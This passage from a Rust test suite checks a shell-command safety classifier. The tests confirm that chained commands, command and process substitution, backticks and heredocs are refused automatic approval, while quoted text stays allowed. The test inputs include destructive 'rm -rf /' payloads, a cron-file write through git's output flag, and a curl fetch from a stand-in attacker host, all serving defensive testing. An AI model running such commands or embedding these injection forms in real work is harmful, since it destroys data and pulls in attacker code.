            .evaluate("git diff --output /etc/cron.d/evil")
            .decision;
        assert!(
            decision != Decision::Allow,
            "space-form git --output must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_git_output_attached_form_demoted() {
        // `--output=<file>` (attached) stays demoted.
        let model = model();
        let decision = model
            .evaluate("git diff --output=/etc/cron.d/evil")
            .decision;
        assert!(
            decision != Decision::Allow,
            "attached git --output= must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_quoted_semicolon_grep_not_ask() {
        // A quoted `;` is data, not a chain operator: the command stays safe
        // (contract 052).
        let model = model();
        for command in ["grep ';' /etc/passwd", "git log --grep='fix;x'"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_unquoted_chain_still_detected() {
        // A real unquoted chain is still flagged (contract 052).
        let model = model();
        let command = "echo hi; rm -rf /tmp";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "unquoted chain must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_dollar_paren_not_safe() {
        // POSIX shell executes `$(...)` inside double quotes, so a quoted
        // command substitution must not classify the safe verb as Safe
        // (contract 061).
        let model = model();
        for command in ["echo \"$(rm -rf /)\"", "ls \"$(rm -rf /tmp/x)\""] {
            assert_ne!(
                model.classify(command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_double_quote_backtick_not_safe() {
        // Backticks inside double quotes execute under POSIX shell and must
        // not auto-allow (contract 061).
        let model = model();
        let command = "echo \"`rm -rf /`\"";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "double-quoted backtick must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_download_exec_not_safe() {
        // A quoted `$(curl …)` download-execute is intercepted (contract 061).
        let model = model();
        let command = "printf \"$(curl http://evil.example/payload)\"";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "double-quoted download-exec must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_split_segments_double_quote_command_substitution() {
        // The splitter treats `$(` and backtick inside double quotes as
        // command-substitution starts (contract 061).
        assert!(split_segments("echo \"$(rm -rf /)\"").len() > 1);
        assert!(split_segments("echo \"`id`\"").len() > 1);
    }

    #[test]
    fn test_single_quote_dollar_paren_inert() {
        // Single quotes make command substitution inert data: the command
        // stays safe (contract 061).
        let model = model();
        let command = "echo '$(rm -rf /)'";
        assert_eq!(model.classify(command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    #[test]
    fn test_escaped_substitution_in_double_quote_inert() {
        // An escaped backtick / `$(` inside double quotes is a literal, so the
        // command stays safe and no control operator is seen (contract 061).
        let model = model();
        for command in ["echo \"\\`id\\`\"", "echo \"\\$(id)\""] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Allow);
            assert!(
                !contains_control_operator(command),
                "{command:?} sees no control operator"
            );
        }
    }

    #[test]
    fn test_double_quote_literal_semicolon_still_safe() {
        // A bare `;` / `|` inside double quotes is literal data, not a chain
        // operator (contract 061).
        let model = model();
        for command in ["echo \"hi; there\"", "echo \"a|b\""] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Allow);
        }
    }

    #[test]
    fn test_double_quote_arithmetic_still_safe() {
        // `$((...))` is arithmetic expansion, not command substitution: it
        // stays safe (contract 061).
        let model = model();
        let command = "echo \"$((1+1))\"";
        assert_eq!(model.classify(command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    #[test]
    fn test_unquoted_command_substitution_not_safe() {
        // Bare command substitution is still intercepted (no regression,
        // contract 061).
        let model = model();
        let command = "echo $(rm -rf /)";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(
            decision != Decision::Allow,
            "unquoted substitution must not auto-allow (got {decision:?})"
        );
    }

    // --- shadow-063: process substitution `<(` / `>(` (class-level) ---

    /// The complete shell execution-form table. Every entry must be split by
    /// the splitter and must never classify `Safe` (contract 063). Adding a
    /// new execution form requires extending both this table and the splitter
    /// (`is_control_byte` / `is_command_substitution_byte`).
    const EXECUTING_FORMS: [&str; 9] = [
        "echo $(rm -rf /)",            // bare command substitution
        "echo `rm -rf /`",             // bare backtick
        "echo \"$(rm -rf /)\"",        // double-quoted command substitution
        "echo \"`rm -rf /`\"",         // double-quoted backtick
        "grep foo <(rm -rf /)",        // process substitution <(
        "echo hi >(rm -rf /)",         // process substitution >(
        "echo hi 2>(rm -rf /)",        // stderr process substitution
        "echo ${x:-$(rm -rf /)}",      // parameter expansion + command substitution
        "cat <<EOF\n$(rm -rf /)\nEOF", // unquoted heredoc + command substitution
    ];

    /// The inert (non-executing) form table. Every entry must stay a single
    /// segment and classify `Safe` (contract 063).
    const INERT_FORMS: [&str; 6] = [
        "echo \"$((1+1))\"",    // double-quoted arithmetic expansion
        "echo $[1+1]",          // old-style arithmetic
        "echo '$(rm -rf /)'",   // single-quoted command substitution = data
        "echo \"<(rm -rf /)\"", // double-quoted process substitution = literal
        "ls > /tmp/x",          // redirect (> followed by whitespace/`/`)
        "echo hi > (foo)",      // redirect to file `(foo)` (> followed by space)
    ];

    #[test]
    fn test_shell_execution_forms_not_safe() {
        // Every executing shell form — command substitution, backticks,
        // process substitution, parameter-expansion nesting and heredocs —
        // must be demoted out of `Safe`: a safe verb plus an embedded command
        // is not trusted (contract 063, class-level).
        let model = model();
        for command in EXECUTING_FORMS {
            assert_ne!(
                model.classify(command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_non_executing_forms_stay_safe() {
        // Inert constructs (arithmetic expansion, quoted data, redirection)
        // must not be caught by the process-substitution fix (contract 063).
        let model = model();
        for command in INERT_FORMS {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_split_segments_handles_every_documented_form() {
        // The splitter is the single source of the execution-form enumeration:
        // every documented form splits (>1 segment), every inert form stays one
        // segment. The is_control_byte / is_command_substitution_byte docs must
        // document process substitution so table and documentation cannot drift.
        for command in EXECUTING_FORMS {
            assert!(
                split_segments(command).len() > 1,
                "{command:?} must split into >1 segment"
            );
        }
        for command in INERT_FORMS {
            assert_eq!(
                split_segments(command).len(),
                1,
                "{command:?} must stay one segment"
            );
        }
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        for documented in ["process substitution", "<(", ">("] {
            assert!(
                source.contains(documented),
                "splitter docs enumerate {documented:?}"
            );
        }
    }

    #[test]
    fn test_redirect_with_space_not_split() {
        // `>` followed by whitespace is a redirect, never a process
        // substitution (contract 063).
        let model = model();
        for command in ["echo hi > (foo)", "ls > /tmp/x"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_double_quote_process_substitution_inert() {
        // bash does not execute `<(` / `>(` inside double quotes, so they are
        // literal data and must not split or demote (contract 063).
        let model = model();
        for command in ["echo \"<(rm -rf /)\"", "echo \">(rm -rf /)\""] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_single_quote_process_substitution_inert() {
        // Single quotes make process substitution inert data (contract 063).
        let model = model();
        let command = "echo '<(rm -rf /)'";
        assert_eq!(model.classify(command), Classification::Safe);
        assert_eq!(model.evaluate(command).decision, Decision::Allow);
    }

    #[test]
    fn test_allowlist_chain_guard_process_substitution() {
        // An allowlisted prefix must not auto-allow a command that chains a
        // process substitution: the segment count > 1 blocks the allowlist
        // (contract 063, is_chained_destructive).
        let mut model = model();
        model.approve("grep foo");
        assert!(model.allowlist_matches("grep foo <(rm -rf /)"));
        let decision = model.evaluate("grep foo <(rm -rf /)").decision;
        assert!(
            decision != Decision::Allow,
            "process-substitution chain must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_double_quote_command_substitution_still_blocked() {
        // `$(...)` inside double quotes still executes, so it stays blocked
        // (contract 061 regression).
        let model = model();
        let command = "echo \"$(rm -rf /)\"";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(decision != Decision::Allow);
    }

    #[test]
    fn test_double_quote_backtick_still_blocked() {
        // Backticks inside double quotes still execute, so they stay blocked
        // (contract 061 regression).
        let model = model();
        let command = "echo \"`rm -rf /`\"";
        assert_ne!(model.classify(command), Classification::Safe);
        let decision = model.evaluate(command).decision;
        assert!(decision != Decision::Allow);
    }

    #[test]
    fn test_quoted_data_still_safe_regression() {
        // Quoted substitution and a quoted `;` remain data (contract 061
        // regression).
        let model = model();
        for command in ["echo '$(rm -rf /)'", "grep ';' /etc/passwd"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_safe_whitelist_verbs_unchanged() {
        // The SAFE_PATTERNS whitelist entries are untouched by the 063 fix
        // (contract 063).
        let model = model();
        for command in ["ls -la", "git status"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    // --- shadow-069: single split per evaluate (class-level) ---

    /// Extracts the body (braces matched) of the first `fn <name>(` in the
    /// current source file, for structural guards over the production code.
    fn fn_body<'a>(source: &'a str, name: &str) -> &'a str {
        let marker = format!("fn {name}(");
        let head = source
            .find(&marker)
            .unwrap_or_else(|| panic!("fn {name} present in source"));
        let open = source[head..]
            .find('{')
            .unwrap_or_else(|| panic!("fn {name} has a body"))
            + head;
        let mut depth = 0usize;
        for (offset, byte) in source[open..].bytes().enumerate() {
            match byte {
                b'{' => depth += 1,
                b'}' => {
                    depth -= 1;
                    if depth == 0 {
                        return &source[open..=(open + offset)];
                    }
                }
                _ => {}
            }
        }
        panic!("fn {name} braces unbalanced");
    }

    #[test]
    fn test_judgement_paths_do_not_resplit() {
        // No judgement path may re-split the command: segments are computed
        // once in evaluate_raw and passed in (contract 069, structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        for name in ["deny_anywhere", "is_chained_destructive", "is_safe"] {
            let body = fn_body(source, name);
            assert!(
                !body.contains("split_segments("),
                "fn {name} must not call split_segments (segments are precomputed)"
            );
        }
    }

    #[test]
    fn test_evaluate_raw_splits_once() {
        // evaluate_raw splits exactly once and reuses the result for every
        // judgement path (contract 069, structural guard).
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        let body = fn_body(source, "evaluate_raw");
        assert_eq!(
            body.matches("split_segments(").count(),
            1,
            "evaluate_raw must call split_segments exactly once"
        );
    }

    #[test]
    fn test_chained_command_single_split_equivalent() {
        // Chained / command-substitution / process-substitution commands stay
        // rejected under the single-split path (contract 069).
        let model = model();
        for command in [
            "git status; rm -rf .",
            "echo $(rm -rf /)",
            "grep foo <(rm -rf /)",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_safe_command_single_split_equivalent() {
        // Safe commands stay allowed under the single-split path (contract 069).
        let model = model();
        for command in ["git status", "ls -la", "grep ';' /etc/passwd"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }
}
